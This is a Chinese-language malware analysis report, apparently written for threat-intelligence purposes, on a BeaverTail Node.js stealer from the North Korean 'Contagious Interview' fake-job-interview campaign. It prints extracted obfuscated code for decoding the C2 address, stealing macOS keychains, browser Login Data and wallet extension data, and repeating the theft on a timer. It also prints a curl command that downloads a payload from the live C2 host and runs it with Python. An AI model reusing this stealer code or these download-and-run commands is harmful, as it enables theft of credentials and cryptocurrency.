# [sample] BeaverTail_DPRK_NodeStealer_9b80897b（朝鲜 Contagious Interview BeaverTail Node.js 跨平台钥匙串与钱包窃密实样）

* **攻击类型**：APT 假招聘技术面试社工投递与跨平台脚本窃密（朝鲜 `Contagious Interview` 行动 · esbuild/UMD 捆绑 npm 依赖掩护 + Base64 分段解码窃密与便携 Python 二阶段后门投放）
* **活跃时间与地区**：2025 年 9 月至 2026 年 12 月归档追踪 · 全球范围（重点面向区块链/Web3、全栈及软件工程求职者） · ZIP 归档体积 `192,851` 字节，解包出单一打包 JavaScript 文件 `758,990` 字符（实测 `760,635` 字节），遍历浏览器 `Default` 及 `Profile 1` 至 `Profile 199` 共 **200** 个配置目录，每 **10 分钟**（`600,000` ms）复采一次并循环 **5** 轮，并在 Windows 端缺失环境时拉取约 **51.48 MB**（`51,476,590` 字节）便携 Python 压缩包 `p9.zip`
* **涉事软件与样本**：
  * **归因组织与行动**：朝鲜 `Lazarus` / `Contagious Interview`（恶意家族 `BeaverTail` 投递与 `InvisibleFerret` 二阶段后门体系）
  * **载荷形态与文件名**：ZIP 容器内单文件 UMD/esbuild 打包 JavaScript：`4a1588e27a3f322e94e490173fe2bfa8d6e2f407b81a77af8787619b0d3d10bd.js`（捆绑 `ajv`、`tough-cookie`、`safe-buffer`、`aws-sign2`、`mime-db`、`mime-types`、`uri-js`、`request` 等开源 npm 模块及版权声明掩护尾部恶意逻辑）
  * **覆盖平台**：通过 `process.platform`（实样中为 `os.platform()[0]`）首字母分支同时适配 macOS（`d`）、Linux（`l`）与 Windows（`w`）
  * **C2 与外传接口**：经 Base64 分段拼接还原为 `http://172[.]86[.]93[.]139:3000`（接口包括 `/uploads` 多文件回传、`/pdown` 拉取 `p9.zip` 便携 Python、`/client/tttttt` 拉取二阶段 Python 载荷 `~/.npc`）
  * **定向窃密目标**：Chrome、Brave、Opera 与 Edge 浏览器 **200** 个配置档下 **8** 类加密货币钱包扩展（`.ldb` / `.log` 数据库）、macOS `/Library/Keychains/login.keychain` 与 `login.keychain-db`、macOS Chrome `Login Data` 以及 Solana 开发者私钥 `~/.config/solana/id.json`
  * **SHA-256 哈希**：归档 ZIP `9b80897b72f3550e594975408677a5a5d6b0b626971e485ead3d85cc7a3530ce`（内部 JS 文件名为 `4a1588e27a3f322e94e490173fe2bfa8d6e2f407b81a77af8787619b0d3d10bd.js`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/BeaverTail_9b80897b72f3_9b80897b72f3550e594975408677a5a5d6b0b626971e485ead3d85cc7a3530ce.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/BeaverTail_9b80897b72f3550e.zip`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假技术面试代码工程投递与 Node.js 执行触发

* **行为序列与强迫交互**：
  1. **借求职面试诱导本地运行**：在朝鲜 `Contagious Interview` 行动链中，攻击者伪装成招聘方或技术面试官，将包含 `BeaverTail` 打包脚本的项目或评估压缩包交付给目标开发者或区块链工程师。
  2. **无弹窗命令行静默启动**：受害者一旦在本地通过 `node` 启动或调试工程脚本，恶意载荷即在后台静默运行，整个脚本自身不创建图形窗口，也不弹出系统密码框或权限询问弹窗。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本归档为单文件打包 JavaScript 载荷，不含前端工程说明文档或聊天的诱骗文案）。

#### 阶段 2：海量开源 npm 依赖稀释与 Base64 字符拼接隐藏

* **行为序列与强迫交互**：
  1. **前 98% 正常依赖库掩护**：脚本全长 `758,990` 字符，前段及主体充斥 `ajv`、`uri-js`、`tough-cookie`、`mime-db`、`request` 等标准 npm 包与开源许可证文本，使静态关键词检索极易被海量良性字符串与公共后缀表稀释。
  2. **尾部自定义 Base64 解码还原敏感接口**：真正的窃密与远控逻辑高度压缩并紧接在 `node_modules/request/index.js` 之后，通过 `St(e)` 与带首字符扰动的 `zt(e)`（先 `slice(1)` 再 Base64 解码）在运行期动态还原 `fs`、`os`、`child_process`、`crypto`、`http://172[.]86[.]93[.]139:3000` 及所有敏感目标路径。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：跨平台全量扫盘窃取 200 个浏览器钱包配置、macOS 钥匙串与 Solana 密钥

* **行为序列与强迫交互**：
  1. **遍历四款主流浏览器的 200 个配置目录**：函数 `oo` 根据 `os.platform()[0]` 分支定位 Windows（`Local/Google/Chrome`、`Local/BraveSoftware/Brave-Browser`、`Roaming/Opera Software/Opera Stable`、`Local/Microsoft/Edge`）、macOS（`~/Library/Application Support/...`）与 Linux（`~/.config/...`）下的浏览器数据目录，随后由 `ao` 函数按索引 `t = 0..199` 依次扫描 `Default` 及 `Profile 1` 到 `Profile 199` 中的 `Local Extension Settings`。
  2. **定向抽取 8 类加密钱包扩展与 Solana 私钥**：针对 8 个拆分为两段 Base64 拼接的钱包扩展 ID 目录（涵盖 MetaMask、BNB Chain、Coinbase、TronLink、Phantom、Coin98 等主流 Web3 钱包），提取内部全部 `.ldb` 与 `.log` 文件流；并在首次扫描时探测 `~/.config/solana/id.json`，若存在则重命名为 `solana_id.txt` 纳入上传队列。
  3. **macOS 钥匙串与 Chrome `Login Data` 专项回传**：当运行于 macOS（`"d" == pl[0]`）时，额外读取 `/Library/Keychains/login.keychain`（不存在则回退 `/Library/Keychains/login.keychain-db`）重命名为 `logkc-db` 上传；同时遍历 `Google/Chrome` 的 `0..199` 配置档，将 `Login Data` 复制为同目录临时文件 `ld_<r>` 后以 `pld_<r>` 名义通过 `POST /uploads`（`multi_file` 表单）外传至 `http://172[.]86[.]93[.]139:3000/uploads`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：10 分钟周期复采与跨平台二阶段 Python 后门投放

* **行为序列与强迫交互**：
  1. **定时循环复采**：脚本启动即执行 `ho()` 完成首轮凭据与钱包收割，并通过 `setInterval(..., 6e5)` 每 **10 分钟**自动复跑一轮，累计执行 **5** 轮以捕获受害者后续解锁或新生成的钱包与凭据数据。
  2. **Windows 端补齐 51.4 MB 便携 Python 环境**：函数 `lo()` 在 Windows 下检查 `%HOME%\.pyp\python.exe` 是否存在；若缺失则调用 `po()` 经 `curl -Lo "%TEMP%\p8.zi" "http://172[.]86[.]93[.]139:3000/pdown"` 分段轮询校验文件大小（基准 `51,476,590` 字节，每 20 秒重试），下载完成后重命名为 `p9.zip` 并执行 `tar -xf` 解压至用户主目录，随后删除压缩包并重启阶段加载逻辑。
  3. **拉取二阶段 Python 后门静默执行**：就绪后请求 `http://172[.]86[.]93[.]139:3000/client/tttttt` 下载二阶段载荷写入 `~/.npc`（Windows 经 `\.pyp\python.exe` 执行，macOS/Linux 直接调用 `python3 "~/.npc"` 启动），完成向全功能远控后门（`InvisibleFerret` 阶段）的权限移交。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **C2 分段 Base64 混淆与平台分支核心片段（实样 `4a1588e2...js` 尾部直接提取）**：
  * 使用首字符干扰解码函数 `zt` 与标准解码函数 `St` 隐蔽拼接 C2 地址 `http://172.86.93.139:3000` 及 OS 判定分支：
    ```javascript
    kt="base64",wt="utf8",xt=require("fs"),jt=require("os"),
    zt=e=>(s1=e.slice(1),Buffer.from(s1,kt).toString(wt));
    var St=e=>Buffer.from(e,kt).toString(wt),
    Et=()=>{let e="aHR0cDovLzE3Mi44Ni45My4xMzk";return St(e+="6")+St("MzAwMA==")};
    // 解码后为: "http://172.86.93.139:3000"
    ```
* **200 个浏览器配置档钱包扫描与 Solana 密钥采集逻辑**：
  * 将 8 个目标钱包扩展 ID 拆分存入数组 `Xt` 与 `eo` 并在循环中重组还原：
    * `nkbihfbeogaeaoehlefnkodbefgpgknn`（MetaMask Chrome）
    * `ejbalbakoplchlghecdalmeeeajnimhm`（MetaMask Edge）
    * `fhbohimaelbohpjbbldcngcnapndodjp`（BNB Chain Wallet）
    * `hnfanknocfeofbddgcijnmhnfnkdnaad`（Coinbase Wallet）
    * `ibnejdfjmmkpcnlpebklmnkoeoihofec`（TronLink Wallet）
    * `bfnaelmomeimhlpmgjnjophhpkkoljpa`（Phantom Wallet）
    * `aeachknmefphepccionboohckonoeemg`（Coin98 Wallet）
    * `hifafgmccdpekplomjjkcfgodnhcellj`（Crypto.com Wallet）
  * macOS 钥匙串、Chrome `Login Data` 及定时循环源码片段（实样原汁片段）：
    ```javascript
    "d"==pl[0]&&await(async()=>{
      let e=[];
      const a=St("TG9naW4gRGF0YQ"), // "Login Data"
            t=St("Y3JlYXRlUmVhZFN0cmVhbQ"), // "createReadStream"
            o=St("L0xpYnJhcnkvS2V5Y2hhaW5zL2xvZ2luLmtleWNoYWlu"), // "/Library/Keychains/login.keychain"
            i=St("bG9na2MtZGI"); // "logkc-db"
      if(pa=`${hd}${o}`,xt[Bt](pa)) ...
      else if(pa+="-db",xt[Bt](pa)) ...
      for(let r=0;r<200;r++){
        const s=`${i}/${0===r?Dt:`${Tt} ${r}`}/${a}`;
        ...
      }
      return to(e),e
    })();
    ho();
    var fo=setInterval((()=>{(mo+=1)<5?ho():clearInterval(fo)}),6e5);
    ```
* **Windows 便携 Python（`51,476,590` 字节 `p9.zip`）与二阶段 `~/.npc` 加载片段**：
  * `po()` 通过 `curl -Lo "<tmpdir>\p8.zi" "http://172.86.93.139:3000/pdown"` 拉取环境包并利用 `tar -xf` 解压至用户目录后启动 `\.pyp\python.exe` 执行下载自 `/client/tttttt` 的 `~/.npc` 脚本；非 Windows 系统直接以 `python3 "<homedir>/.npc"` 拉起。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无新增独立外部网页报告（本档案依据原始样本逆向档案与本地落盘实样代码静态提取整理）。
* **真实下载样本**：
  * `BeaverTail`（归档内含 `4a1588e27a3f322e94e490173fe2bfa8d6e2f407b81a77af8787619b0d3d10bd.js`）| SHA-256：`9b80897b72f3550e594975408677a5a5d6b0b626971e485ead3d85cc7a3530ce` | 来源：本地归档实样（`local_verified_archive`） | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/BeaverTail_9b80897b72f3_9b80897b72f3550e594975408677a5a5d6b0b626971e485ead3d85cc7a3530ce.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/BeaverTail_9b80897b72f3550e.zip`
